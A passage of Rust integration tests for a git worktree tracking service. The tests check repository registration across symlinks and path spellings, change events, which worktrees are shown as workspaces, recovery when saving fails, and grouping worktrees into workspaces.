    let mut events = fx.ctx.events.subscribe();
    look_now(&fx, &repo).await;
    assert_eq!(kinds(&mut events), ["created", "changed"]);

    git(&dir, &["worktree", "remove", path_text]);
    git(&dir, &["worktree", "add", "-b", "two", path_text]);
    look_now(&fx, &repo).await;

    assert_eq!(
        kinds(&mut events),
        ["removed", "created", "changed"],
        "the worktree at {path_text} was removed and another made in its place"
    );
}

/// Git names a submodule's main worktree after its git folder
/// (`<super>/.git/modules/<name>`), not after its checkout.
#[tokio::test]
async fn a_submodule_is_registered_as_its_checkout_and_lists_it() {
    let fx = Fixture::new();
    let outer = fx.repo("outer");
    let inner = fx.repo("inner-source");
    git(
        &outer,
        &[
            "-c",
            "protocol.file.allow=always",
            "submodule",
            "--quiet",
            "add",
            inner.to_str().unwrap(),
            "sub",
        ],
    );
    let checkout = outer.join("sub");

    let repo = fx
        .service
        .add_repo(checkout.to_str().unwrap())
        .await
        .unwrap();
    let listed = fx.service.worktrees(&repo.id).await.unwrap();

    assert_eq!(
        (repo.path.as_str(), listed[0].path.as_str()),
        (checkout.to_str().unwrap(), checkout.to_str().unwrap()),
        "an agent started in {} matches no listed worktree",
        checkout.display()
    );
}

/// Same for a repository made with `git init --separate-git-dir`.
#[tokio::test]
async fn a_repository_with_a_separate_git_dir_is_registered_as_its_checkout() {
    let fx = Fixture::new();
    let checkout = fx.root.join("work");
    std::fs::create_dir_all(&checkout).unwrap();
    let git_dir = fx.root.join("elsewhere.git");
    git(
        &checkout,
        &[
            "init",
            "--quiet",
            "--initial-branch=main",
            "--separate-git-dir",
            git_dir.to_str().unwrap(),
        ],
    );
    git(
        &checkout,
        &["commit", "--quiet", "--allow-empty", "-m", "first"],
    );

    let repo = fx
        .service
        .add_repo(checkout.to_str().unwrap())
        .await
        .unwrap();
    let listed = fx.service.worktrees(&repo.id).await.unwrap();

    assert_eq!(
        (repo.path.as_str(), listed[0].path.as_str()),
        (checkout.to_str().unwrap(), checkout.to_str().unwrap()),
    );
    assert!(fx
        .service
        .worktree_root(checkout.to_str().unwrap())
        .await
        .is_ok());
}

/// A repository is registered under the path git gave on that day. When the
/// same directory later answers to another path (a parent moved and
/// symlinked back, a case-only rename), the entry follows it: its path stays
/// the main worktree's path, and adding it again finds the same entry.
#[tokio::test]
async fn a_repository_whose_path_changed_form_is_still_one_repository() {
    let fx = Fixture::new();
    let home = fx.root.join("code");
    std::fs::create_dir_all(&home).unwrap();
    let dir = home.join("alpha");
    std::fs::create_dir_all(&dir).unwrap();
    git(&dir, &["init", "--quiet", "--initial-branch=main"]);
    git(&dir, &["commit", "--quiet", "--allow-empty", "-m", "first"]);
    let repo = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();

    // `code` moves to another disk and a symlink is left in its place.
    let moved = fx.root.join("volume");
    std::fs::rename(&home, &moved).unwrap();
    std::os::unix::fs::symlink(&moved, &home).unwrap();

    let again = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    let all = fx.service.list(None).await.unwrap();
    let mains: Vec<(&str, &str)> = all
        .iter()
        .map(|listed| (listed.repo.path.as_str(), listed.worktrees[0].path.as_str()))
        .collect();

    assert_eq!(again.id, repo.id, "registered twice: {mains:?}");
    assert_eq!(
        all.len(),
        1,
        "the same worktrees under two repositories: {mains:?}"
    );
    assert_eq!(
        mains[0].0, mains[0].1,
        "the repository's path is not its main worktree's path"
    );
}

/// Two entries for one repository in `repos.json` are read as one. With two,
/// a worktree the app makes through one entry was seen by the other as made
/// outside the app, and the agents service could credit it to an agent.
#[tokio::test]
async fn a_worktree_the_app_made_is_never_announced_as_external() {
    let fx = Fixture::polling();
    let dir = fx.repo("alpha");
    let path = dir.to_str().unwrap();
    std::fs::create_dir_all(fx.ctx.data_dir.join("worktrees")).unwrap();
    std::fs::write(
        store_path(&fx.ctx),
        json!([
            { "id": "one", "path": path, "name": "alpha" },
            { "id": "two", "path": path, "name": "alpha" },
        ])
        .to_string(),
    )
    .unwrap();
    let ctx = Context {
        events: EventBus::new(),
        data_dir: fx.ctx.data_dir.clone(),
    };
    let service = Service::with_options(
        ctx.clone(),
        watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_millis(30),
            watch: false,
        },
    );
    assert_eq!(service.repos().len(), 1, "one repository, named twice");
    let repo = service.repos().remove(0);
    assert_eq!(repo.id, "one");
    // It has had its first look.
    tokio::time::sleep(Duration::from_millis(300)).await;
    let mut events = ctx.events.subscribe();

    service.create(create(&repo, "feature")).await.unwrap();
    tokio::time::sleep(Duration::from_millis(500)).await;

    let origins: Vec<String> = std::iter::from_fn(|| events.try_recv().ok())
        .filter(|event| event.kind == "created")
        .map(|event| event.payload["origin"].as_str().unwrap().to_string())
        .collect();
    assert_eq!(origins, ["app"]);
}

/// The branch a worktree is on is part of what a workspace shows. Checking
/// out another branch touches only `HEAD` (and `worktrees/<name>/HEAD`).
#[tokio::test]
async fn a_branch_switch_is_noticed_without_waiting_for_the_regular_look() {
    let fx = Fixture::watching();
    let (dir, _repo) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    let mut events = fx.ctx.events.subscribe();
    git(
        &dir,
        &["worktree", "add", "-b", "feature", path.to_str().unwrap()],
    );
    assert_eq!(next_event(&mut events).await.kind, "created");
    assert_eq!(next_event(&mut events).await.kind, "changed");

    git(&path, &["checkout", "--quiet", "-b", "renamed"]);

    let changed = tokio::time::timeout(Duration::from_secs(3), next_of(&mut events, "changed"))
        .await
        .expect("worktrees/changed within 3s of the branch switch");
    assert_eq!(changed.kind, "changed");
}

/// However the repository is pointed at, it is registered
/// once and under git's own spelling of its main worktree.
#[tokio::test]
async fn symlinked_and_other_spellings_register_the_same_repository() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    let link = fx.root.join("link");
    std::os::unix::fs::symlink(&dir, &link).unwrap();
    // On macOS the temp dir is under /var, a symlink to /private/var.
    let uncanonical = fx._tmp.path().join("alpha");
    let dotted = format!("{}/../alpha/", dir.display());
    let mut spellings = vec![
        link.to_str().unwrap().to_string(),
        uncanonical.to_str().unwrap().to_string(),
        dotted,
    ];
    let upper = fx.root.join("ALPHA");
    if upper.is_dir() {
        // A case-insensitive file system.
        spellings.push(upper.to_str().unwrap().to_string());
    }
    for spelling in spellings {
        let again = fx.service.add_repo(&spelling).await.unwrap();
        assert_eq!(again, repo, "{spelling}");
    }
    assert_eq!(fx.service.repos().len(), 1);
}

/// A worktree the app is asked to make at a path spelled
/// through a symlink is listed canonically and announced as the app's.
#[tokio::test]
async fn a_worktree_made_through_a_symlinked_path_is_the_apps_and_canonical() {
    let fx = Fixture::new();
    let (_dir, repo) = fx.registered("alpha").await;
    let wanted = fx._tmp.path().join("via-link");
    let mut events = fx.ctx.events.subscribe();

    let mut request = create(&repo, "feature");
    request.path = Some(wanted.to_str().unwrap().to_string());
    let made = fx.service.create(request).await.unwrap();

    assert_eq!(made.path, fx.root.join("via-link").to_str().unwrap());
    let created = next_of(&mut events, "created").await;
    assert_eq!(created.payload["origin"], "app");
    assert_eq!(created.payload["path"], json!(made.path));
}

// ---------------------------------------------------------------------------
// Which worktrees are the user's workspaces (`shown`).

async fn shown(service: &Service, repo: &Repo) -> Vec<(String, bool)> {
    let worktrees = service.worktrees(&repo.id).await.unwrap();
    worktrees
        .into_iter()
        .map(|worktree| {
            let name = Path::new(&worktree.path).file_name().unwrap();
            (name.to_str().unwrap().to_string(), worktree.shown)
        })
        .collect()
}

fn flags(list: &[(&str, bool)]) -> Vec<(String, bool)> {
    list.iter()
        .map(|(name, shown)| (name.to_string(), *shown))
        .collect()
}

#[tokio::test]
async fn only_the_main_worktree_and_those_the_app_or_the_user_made_are_shown() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    // Made by hand, or by some tool: listed, but not a workspace.
    let outside = fx.root.join("outside");
    git(
        &dir,
        &["worktree", "add", "-b", "theirs", outside.to_str().unwrap()],
    );
    let mut events = fx.ctx.events.subscribe();
    look_now(&fx, &repo).await;
    let created = events.try_recv().unwrap();
    assert_eq!(
        (created.kind.as_str(), &created.payload["shown"]),
        ("created", &json!(false))
    );

    // Made through the app.
    let made = fx.service.create(create(&repo, "mine")).await.unwrap();
    assert!(made.shown);
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("alpha-mine", true), ("outside", false)])
    );

    // The user chooses to show the other one, and to hide it again.
    kinds(&mut events);
    let outside_text = outside.to_str().unwrap();
    let now = fx.service.show(outside_text).await.unwrap();
    assert!(now.shown);
    assert_eq!(kinds(&mut events), ["changed"]);
    // Asking twice changes nothing and says nothing.
    fx.service.show(outside_text).await.unwrap();
    assert_eq!(kinds(&mut events), Vec::<String>::new());
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("alpha-mine", true), ("outside", true)])
    );

    // It is remembered by the next daemon.
    let restarted = Service::with_options(
        Context {
            events: EventBus::new(),
            data_dir: fx.ctx.data_dir.clone(),
        },
        watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_secs(3600),
            watch: false,
        },
    );
    assert_eq!(
        shown(&restarted, &repo).await,
        flags(&[("alpha", true), ("alpha-mine", true), ("outside", true)])
    );
    drop(restarted);

    let hidden = fx.service.hide(outside_text).await.unwrap();
    assert!(!hidden.shown);
    assert_eq!(kinds(&mut events), ["changed"]);
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("alpha-mine", true), ("outside", false)])
    );
    assert!(outside.is_dir(), "hiding touches nothing on disk");
}

#[tokio::test]
async fn showing_and_hiding_refuse_what_is_not_a_linked_worktree() {
    let fx = manual();
    let (dir, _repo) = fx.registered("alpha").await;
    let unregistered = fx.repo("beta");
    let dir_text = dir.to_str().unwrap();

    // A main worktree is always shown.
    assert!(fx.service.show(dir_text).await.unwrap().shown);
    assert!(invalid(fx.service.hide(dir_text).await.unwrap_err()).contains("always shown"));

    for path in [
        dir.join("README.md"),
        fx.root.join("nowhere"),
        unregistered.clone(),
    ] {
        for result in [
            fx.service.show(path.to_str().unwrap()).await,
            fx.service.hide(path.to_str().unwrap()).await,
        ] {
            assert!(
                matches!(result, Err(Error::NotFound(_))),
                "{}: {result:?}",
                path.display()
            );
        }
    }
    assert!(matches!(
        fx.service.show("relative/path").await,
        Err(Error::Invalid(_))
    ));
}

#[tokio::test]
async fn a_worktree_an_agent_of_the_app_made_is_shown() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("agents");
    git(
        &dir,
        &["worktree", "add", "-b", "agents", path.to_str().unwrap()],
    );
    look_now(&fx, &repo).await;
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("agents", false)])
    );
    let mut events = fx.ctx.events.subscribe();

    // What the agents service publishes once it knows whose it is.
    fx.ctx.events.publish(
        "agents",
        "worktree_spawned",
        json!({
            "repo": repo.path,
            "path": path,
            "branch": "agents",
            "agent": { "kind": "chat", "id": "c1", "provider": "claude", "worktree": dir },
        }),
    );

    let changed = next_event(&mut events).await;
    assert_eq!(changed.kind, "changed");
    assert_eq!(changed.payload, json!({ "repo": repo.path }));
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("agents", true)])
    );
}

/// Shown is about a worktree, not about a path: when something else removes
/// it and makes another in its place, that one is not a workspace.
#[tokio::test]
async fn a_worktree_made_again_at_a_shown_path_by_something_else_is_not_shown() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let made = fx.service.create(create(&repo, "mine")).await.unwrap();
    assert!(made.shown);

    git(&dir, &["worktree", "remove", &made.path]);
    git(&dir, &["worktree", "add", "-b", "theirs", &made.path]);
    let mut events = fx.ctx.events.subscribe();
    look_now(&fx, &repo).await;

    let removed = events.try_recv().unwrap();
    assert_eq!(removed.kind, "removed");
    let created = events.try_recv().unwrap();
    assert_eq!(
        (created.kind.as_str(), &created.payload["shown"]),
        ("created", &json!(false))
    );
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("alpha-mine", false)])
    );
}

/// The same while the daemon was not running, and a shown worktree that is
/// simply gone by then is forgotten.
#[tokio::test]
async fn what_happened_to_shown_worktrees_while_the_daemon_was_stopped_is_caught_up_with() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let replaced = fx.service.create(create(&repo, "replaced")).await.unwrap();
    let gone = fx.service.create(create(&repo, "gone")).await.unwrap();
    let kept = fx.service.create(create(&repo, "kept")).await.unwrap();
    let file = fx.ctx.data_dir.join("worktrees/shown.json");
    assert!(std::fs::read_to_string(&file).unwrap().contains(&gone.path));

    git(&dir, &["worktree", "remove", &replaced.path]);
    git(&dir, &["worktree", "add", "-b", "theirs", &replaced.path]);
    git(&dir, &["worktree", "remove", &gone.path]);

    let ctx = Context {
        events: EventBus::new(),
        data_dir: fx.ctx.data_dir.clone(),
    };
    let mut events = ctx.events.subscribe();
    let restarted = Service::with_options(
        ctx.clone(),
        watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_secs(3600),
            watch: false,
        },
    );
    // Right from the start, before the first look.
    assert_eq!(
        shown(&restarted, &repo).await,
        flags(&[
            ("alpha", true),
            ("alpha-kept", true),
            ("alpha-replaced", false)
        ])
    );

    // Its first look tells everyone what there is now.
    let listed = next_of(&mut events, "listed").await;
    assert_eq!(
        listed.payload,
        json!({
            "repo": repo.path,
            "repo_id": repo.id,
            "worktrees": [dir, kept.path, replaced.path],
        })
    );
    let saved = std::fs::read_to_string(&file).unwrap();
    assert!(saved.contains(&kept.path));
    assert!(!saved.contains(&gone.path) && !saved.contains(&replaced.path));
}

/// Before there was a list of shown worktrees, every worktree was a
/// workspace. Starting without one shows only the main worktrees.
#[tokio::test]
async fn with_no_record_yet_only_main_worktrees_are_shown() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("earlier");
    git(
        &dir,
        &["worktree", "add", "-b", "earlier", path.to_str().unwrap()],
    );
    assert!(!fx.ctx.data_dir.join("worktrees/shown.json").exists());

    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("earlier", false)])
    );
}

/// Locking a worktree writes one file in the folder git keeps for it.
#[tokio::test]
async fn a_lock_is_noticed_without_waiting_for_the_regular_look() {
    let fx = Fixture::watching();
    let (dir, _repo) = fx.registered("alpha").await;
    let path = fx.root.join("elsewhere");
    let mut events = fx.ctx.events.subscribe();
    git(
        &dir,
        &["worktree", "add", "-b", "feature", path.to_str().unwrap()],
    );
    assert_eq!(next_event(&mut events).await.kind, "created");
    assert_eq!(next_event(&mut events).await.kind, "changed");

    git(&dir, &["worktree", "lock", path.to_str().unwrap()]);

    tokio::time::timeout(Duration::from_secs(3), next_of(&mut events, "changed"))
        .await
        .expect("worktrees/changed within 3s of the lock");
}

// ---------------------------------------------------------------------------
// What is on disk cannot be read or written, and repositories that turn out
// to be the same one.

/// Makes saving `data/worktrees/<file>` fail until the returned path is
/// removed: a folder is where the list is written before it is renamed.
fn block_saving(fx: &Fixture, file: &str) -> PathBuf {
    let in_the_way = fx.ctx.data_dir.join(format!("worktrees/{file}.tmp"));
    std::fs::create_dir_all(&in_the_way).unwrap();
    in_the_way
}

/// A second daemon start over the fixture's data, which looks only once.
fn restarted(fx: &Fixture) -> (Service, Context) {
    let ctx = Context {
        events: EventBus::new(),
        data_dir: fx.ctx.data_dir.clone(),
    };
    let options = watch::Options {
        quiet: Duration::from_millis(20),
        poll: Duration::from_secs(3600),
        watch: false,
    };
    (Service::with_options(ctx.clone(), options), ctx)
}

#[tokio::test]
async fn repositories_stay_as_they_were_when_the_list_cannot_be_saved() {
    let fx = manual();
    let (_, alpha) = fx.registered("alpha").await;
    let (_, beta) = fx.registered("beta").await;
    let gamma = fx.repo("gamma");
    let in_the_way = block_saving(&fx, "repos.json");
    let mut events = fx.ctx.events.subscribe();

    let added = fx.service.add_repo(gamma.to_str().unwrap()).await;
    assert!(matches!(added, Err(Error::Io(_))), "{added:?}");
    let removed = fx.service.remove_repo(&alpha.id);
    assert!(matches!(removed, Err(Error::Io(_))), "{removed:?}");

    // As before and in the same order, and nobody was told otherwise.
    assert_eq!(fx.service.repos(), vec![alpha.clone(), beta.clone()]);
    assert_eq!(kinds(&mut events), Vec::<String>::new());

    std::fs::remove_dir(&in_the_way).unwrap();
    fx.service.remove_repo(&alpha.id).unwrap();
    let gamma = fx.service.add_repo(gamma.to_str().unwrap()).await.unwrap();
    assert_eq!(fx.service.repos(), vec![beta, gamma]);
}

#[tokio::test]
async fn a_repository_named_twice_is_one_even_when_that_cannot_be_saved() {
    let fx = manual();
    let (_, repo) = fx.registered("alpha").await;
    let twice = json!([repo, { "id": "two", "path": repo.path, "name": "alpha" }]).to_string();
    std::fs::write(store_path(&fx.ctx), &twice).unwrap();
    block_saving(&fx, "repos.json");

    let (service, ctx) = restarted(&fx);
    assert_eq!(service.repos(), vec![repo]);
    assert_eq!(std::fs::read_to_string(store_path(&ctx)).unwrap(), twice);
}

#[tokio::test]
async fn a_store_that_cannot_be_opened_starts_empty_too() {
    let fx = manual();
    std::fs::create_dir_all(store_path(&fx.ctx)).unwrap();
    let (service, _) = restarted(&fx);
    assert!(service.repos().is_empty());
}

/// Without a Tokio runtime nothing can be watched, but the service works.
#[test]
fn a_service_made_outside_a_runtime_still_lists() {
    let runtime = tokio::runtime::Runtime::new().unwrap();
    let (fx, repo) = runtime.block_on(async {
        let fx = manual();
        let (_, repo) = fx.registered("alpha").await;
        (fx, repo)
    });
    let (service, _) = restarted(&fx);
    assert_eq!(service.repos(), vec![repo.clone()]);
    let worktrees = runtime.block_on(service.worktrees(&repo.id)).unwrap();
    assert_eq!(worktrees.len(), 1);
    service.remove_repo(&repo.id).unwrap();
    assert!(service.repos().is_empty());
}

/// Two entries for one repository: registered at `code/alpha`, then again at
/// `volume/alpha` after `code` was moved there, and only then was a link left
/// in its place. Returns both entries, the older one first.
async fn registered_twice(fx: &Fixture) -> (Repo, Repo) {
    let (_, old) = fx.registered("code/alpha").await;
    std::fs::rename(fx.root.join("code"), fx.root.join("volume")).unwrap();
    let moved = fx.root.join("volume/alpha");
    let new = fx.service.add_repo(moved.to_str().unwrap()).await.unwrap();
    assert_ne!(old.id, new.id);
    std::os::unix::fs::symlink(fx.root.join("volume"), fx.root.join("code")).unwrap();
    (old, new)
}

#[tokio::test]
async fn an_entry_that_turns_out_to_be_another_repository_is_dropped() {
    let fx = manual();
    let (old, new) = registered_twice(&fx).await;
    let mut events = fx.ctx.events.subscribe();

    let listed = fx.service.list(None).await.unwrap();
    let repos: Vec<&Repo> = listed.iter().map(|listed| &listed.repo).collect();
    assert_eq!(repos, [&new], "the same worktrees are not listed twice");
    assert_eq!(fx.service.repos(), vec![new.clone()]);
    // Whoever shows either path hears that it changed.
    let changed: Vec<Event> = std::iter::from_fn(|| events.try_recv().ok()).collect();
    let paths: Vec<&str> = changed
        .iter()
        .map(|event| event.payload["repo"].as_str().unwrap())
        .collect();
    assert_eq!(paths, [&old.path, &new.path]);

    let (reloaded, _) = restarted(&fx);
    assert_eq!(reloaded.repos(), vec![new]);
}

#[tokio::test]
async fn asking_for_a_dropped_entry_by_id_says_it_is_unknown() {
    let fx = manual();
    let (old, new) = registered_twice(&fx).await;
    let asked = fx.service.worktrees(&old.id).await;
    assert!(matches!(asked, Err(Error::NotFound(_))), "{asked:?}");
    assert_eq!(fx.service.worktrees(&new.id).await.unwrap().len(), 1);
}

/// The entry is only found to be the other repository once git is asked. That
/// must happen before the worktree is made, or it is made and then reported
/// as a failure.
#[tokio::test]
async fn a_worktree_made_through_an_entry_that_is_dropped_belongs_to_the_one_that_stays() {
    let fx = manual();
    let (old, new) = registered_twice(&fx).await;
    let mut events = fx.ctx.events.subscribe();

    let made = fx.service.create(create(&old, "feature")).await.unwrap();

    assert_eq!(made.repo, new.id);
    assert_eq!(made.branch.as_deref(), Some("feature"));
    assert!(made.shown);
    let created = next_of(&mut events, "created").await;
    assert_eq!(created.payload["repo_id"], json!(new.id));
    assert_eq!(created.payload["path"], json!(made.path));
    assert_eq!(created.payload["origin"], "app");
    assert_eq!(fx.service.repos(), vec![new.clone()]);
    assert_eq!(fx.service.worktrees(&new.id).await.unwrap()[1], made);
}

#[tokio::test]
async fn adding_a_repository_that_has_two_entries_returns_the_one_that_stays() {
    let fx = manual();
    let (_, new) = registered_twice(&fx).await;
    let again = fx.service.add_repo(&new.path).await.unwrap();
    assert_eq!(again, new);
    assert_eq!(fx.service.repos(), vec![new]);
}

#[tokio::test]
async fn a_repository_keeps_its_path_until_a_new_one_can_be_saved() {
    let fx = manual();
    let (_, repo) = fx.registered("code/alpha").await;
    let made = fx.service.create(create(&repo, "feature")).await.unwrap();
    std::fs::rename(fx.root.join("code"), fx.root.join("volume")).unwrap();
    std::os::unix::fs::symlink(fx.root.join("volume"), fx.root.join("code")).unwrap();
    let in_the_way = block_saving(&fx, "repos.json");

    // It is listed all the same.
    let listed = fx.service.list(None).await.unwrap();
    assert_eq!(listed[0].repo, repo);
    assert_eq!(listed[0].worktrees.len(), 2);
    assert_eq!(fx.service.repos(), vec![repo.clone()]);

    std::fs::remove_dir(&in_the_way).unwrap();
    fx.service.list(None).await.unwrap();
    let now = fx.service.repos().remove(0);
    assert_eq!(now.id, repo.id);
    assert_eq!(now.path, fx.root.join("volume/alpha").to_str().unwrap());
    // What was a workspace before the move still is one.
    let worktrees = fx.service.worktrees(&repo.id).await.unwrap();
    assert!(worktrees[1].shown, "{} is not shown", made.path);
}

#[tokio::test]
async fn a_worktree_is_shown_and_hidden_past_a_repository_that_disappeared() {
    let fx = manual();
    let (gone_dir, _) = fx.registered("gone").await;
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("outside");
    let path = path.to_str().unwrap();
    git(&dir, &["worktree", "add", "--detach", path]);
    std::fs::remove_dir_all(&gone_dir).unwrap();

    assert!(fx.service.show(path).await.unwrap().shown);
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("outside", true)])
    );
    assert!(!fx.service.hide(path).await.unwrap().shown);
}

/// The app can be asked for a worktree before the repository had its first
/// look. Those already there are then not mistaken for new ones.
#[tokio::test]
async fn creating_a_worktree_before_the_first_look_announces_only_that_one() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let earlier = fx.root.join("earlier");
    git(
        &dir,
        &["worktree", "add", "--detach", earlier.to_str().unwrap()],
    );
    fx.service.inner.lock_seen().clear();
    let mut events = fx.ctx.events.subscribe();

    let made = fx.service.create(create(&repo, "mine")).await.unwrap();

    let listed = events.try_recv().unwrap();
    assert_eq!(listed.kind, "listed");
    assert_eq!(listed.payload["worktrees"], json!([dir, earlier]));
    let created = events.try_recv().unwrap();
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["path"], json!(made.path));
    assert_eq!(kinds(&mut events), ["changed"]);
}

/// Git locks a worktree with the reason `initializing` while it sets it up.
/// Nothing is watched and there is no regular look here, so only coming back
/// for it can notice that it is ready.
#[tokio::test]
async fn a_worktree_that_was_not_ready_at_the_first_look_is_come_back_for() {
    let fx = manual();
    let (dir, _) = fx.registered("alpha").await;
    let path = fx.root.join("half");
    let path_text = path.to_str().unwrap();
    git(&dir, &["worktree", "add", "-b", "half", path_text]);
    git(
        &dir,
        &["worktree", "lock", "--reason", "initializing", path_text],
    );

    let (_service, ctx) = restarted(&fx);
    let mut events = ctx.events.subscribe();
    let listed = next_event(&mut events).await;
    assert_eq!(listed.kind, "listed");
    assert_eq!(listed.payload["worktrees"], json!([dir]));

    git(&dir, &["worktree", "unlock", path_text]);
    let created = next_event(&mut events).await;
    assert_eq!(created.kind, "created");
    assert_eq!(created.payload["path"], json!(path));
    assert_eq!(created.payload["branch"], "half");
}

/// One repository whose folder is gone does not stop the regular look at the
/// others.
#[tokio::test]
async fn a_repository_that_disappeared_does_not_hide_news_of_the_others() {
    let fx = Fixture::polling();
    let (gone_dir, _) = fx.registered("gone").await;
    let (dir, repo) = fx.registered("alpha").await;
    std::fs::remove_dir_all(&gone_dir).unwrap();
    let mut events = fx.ctx.events.subscribe();

    let path = fx.root.join("elsewhere");
    git(
        &dir,
        &["worktree", "add", "--detach", path.to_str().unwrap()],
    );
    // A look while the folder was being deleted may have seen it change.
    let created = next_of(&mut events, "created").await;
    assert_eq!(created.payload["repo_id"], repo.id);
    assert_eq!(fx.service.repos().len(), 2, "it stays registered");
}

/// The bus keeps a limited number of events for a slow listener. Falling
/// behind loses some of them, not the ones after.
#[tokio::test]
async fn an_agents_worktree_is_shown_even_after_a_flood_of_other_events() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let path = fx.root.join("agents");
    git(
        &dir,
        &["worktree", "add", "--detach", path.to_str().unwrap()],
    );
    // This test's task does not yield in between, so the service cannot read.
    for _ in 0..3000 {
        fx.ctx.events.publish("terminal", "output", ());
    }
    // News that names no worktree is passed over as well.
    let events = &fx.ctx.events;
    events.publish("agents", "worktree_spawned", json!({ "repo": repo.path }));
    events.publish(
        "agents",
        "worktree_spawned",
        json!({ "repo": repo.path, "path": path }),
    );
    let mut heard = fx.ctx.events.subscribe();

    assert_eq!(next_event(&mut heard).await.kind, "changed");
    assert_eq!(
        shown(&fx.service, &repo).await,
        flags(&[("alpha", true), ("agents", true)])
    );
}

// ---------------------------------------------------------------------------
// Workspaces: groups of worktrees.

/// The repository's workspaces, each as the directory names of its
/// worktrees, main first.
async fn workspaces(service: &Service, repo: &Repo) -> Vec<(String, Vec<String>)> {
    let listed = service.list(Some(&repo.id)).await.unwrap();
    let listed = listed.into_iter().next().unwrap();
    // Every shown worktree names the workspace that holds it.
    for worktree in &listed.worktrees {
        let holder = listed
            .workspaces
            .iter()
            .find(|group| group.worktrees.contains(&worktree.path))
            .map(|group| group.id.clone());
        assert_eq!(worktree.workspace, holder, "{}", worktree.path);
        assert_eq!(worktree.shown, holder.is_some(), "{}", worktree.path);
    }
    listed
        .workspaces
        .into_iter()
        .map(|group| {
            let names = group
                .worktrees
                .iter()
                .map(|path| {
                    let name = Path::new(path).file_name().unwrap();
                    name.to_str().unwrap().to_string()
                })
                .collect();
            (group.id, names)
        })
        .collect()
}

fn names(groups: &[(String, Vec<String>)]) -> Vec<Vec<String>> {
    groups.iter().map(|(_, names)| names.clone()).collect()
}

fn of(list: &[&[&str]]) -> Vec<Vec<String>> {
    list.iter()
        .map(|names| names.iter().map(|name| name.to_string()).collect())
        .collect()
}

#[tokio::test]
async fn each_worktree_the_app_makes_is_a_workspace_unless_it_joins_one() {
    let fx = manual();
    let (_dir, repo) = fx.registered("alpha").await;
    let a = fx.service.create(create(&repo, "a")).await.unwrap();
    let groups = workspaces(&fx.service, &repo).await;
    assert_eq!(groups[0].0, format!("main:{}", repo.id));
    assert!(groups[1].0.starts_with("ws_"));
    assert_eq!(a.workspace.as_deref(), Some(groups[1].0.as_str()));
    assert_eq!(names(&groups), of(&[&["alpha"], &["alpha-a"]]));

    let mut events = fx.ctx.events.subscribe();
    let b = fx
        .service
        .create(CreateWorktree {
            workspace: Some(groups[1].0.clone()),
            ..create(&repo, "b")
        })
        .await
        .unwrap();
    assert_eq!(b.workspace, a.workspace);
    assert_eq!(kinds(&mut events), ["created", "changed"]);
    assert_eq!(
        names(&workspaces(&fx.service, &repo).await),
        of(&[&["alpha"], &["alpha-a", "alpha-b"]])
    );

    // Nothing joins main, nor a workspace that is not there; git is not
    // even asked.
    let into_main = fx
        .service
        .create(CreateWorktree {
            workspace: Some(format!("main:{}", repo.id)),
            ..create(&repo, "c")
        })
        .await;
    assert!(matches!(into_main, Err(Error::Invalid(_))), "{into_main:?}");
    let unknown = fx
        .service
        .create(CreateWorktree {
            workspace: Some("ws_nope".into()),
            ..create(&repo, "c")
        })
        .await;
    assert!(matches!(unknown, Err(Error::NotFound(_))), "{unknown:?}");
    assert_eq!(fx.service.worktrees(&repo.id).await.unwrap().len(), 3);
}

#[tokio::test]
async fn worktrees_move_between_workspaces_and_split_out_but_never_into_or_out_of_main() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let a = fx.service.create(create(&repo, "a")).await.unwrap();
    let b = fx.service.create(create(&repo, "b")).await.unwrap();
    let into = |path: &str, workspace: Option<&str>| MoveWorktree {
        repo: repo.id.clone(),
        path: path.into(),
        workspace: workspace.map(str::to_string),
    };
    let mut events = fx.ctx.events.subscribe();

    let moved = fx
        .service
        .move_worktree(into(&b.path, a.workspace.as_deref()))
        .await
        .unwrap();
    assert_eq!(Some(moved.id.clone()), a.workspace);
    assert_eq!(moved.worktrees, [a.path.clone(), b.path.clone()]);
    assert_eq!(kinds(&mut events), ["changed"]);
    // b's own workspace was left empty and is gone.
    assert_eq!(
        names(&workspaces(&fx.service, &repo).await),
        of(&[&["alpha"], &["alpha-a", "alpha-b"]])
    );

    // Out into a workspace of its own again.
    let split = fx.service.move_worktree(into(&a.path, None)).await.unwrap();
    assert_ne!(Some(split.id.clone()), a.workspace);
    assert_eq!(kinds(&mut events), ["changed"]);
    assert_eq!(
        names(&workspaces(&fx.service, &repo).await),
        of(&[&["alpha"], &["alpha-b"], &["alpha-a"]])
    );
    // Already alone: it stays where it is, and nothing is said.
    let again = fx.service.move_worktree(into(&a.path, None)).await.unwrap();
    assert_eq!(again.id, split.id);
    assert_eq!(kinds(&mut events), Vec::<String>::new());

    let main = format!("main:{}", repo.id);
    let refused = [
        fx.service
            .move_worktree(into(dir.to_str().unwrap(), Some(&split.id)))
            .await,
        fx.service.move_worktree(into(&a.path, Some(&main))).await,
    ];
    for result in refused {
        assert!(matches!(result, Err(Error::Invalid(_))), "{result:?}");
    }
    let unknown = fx
        .service
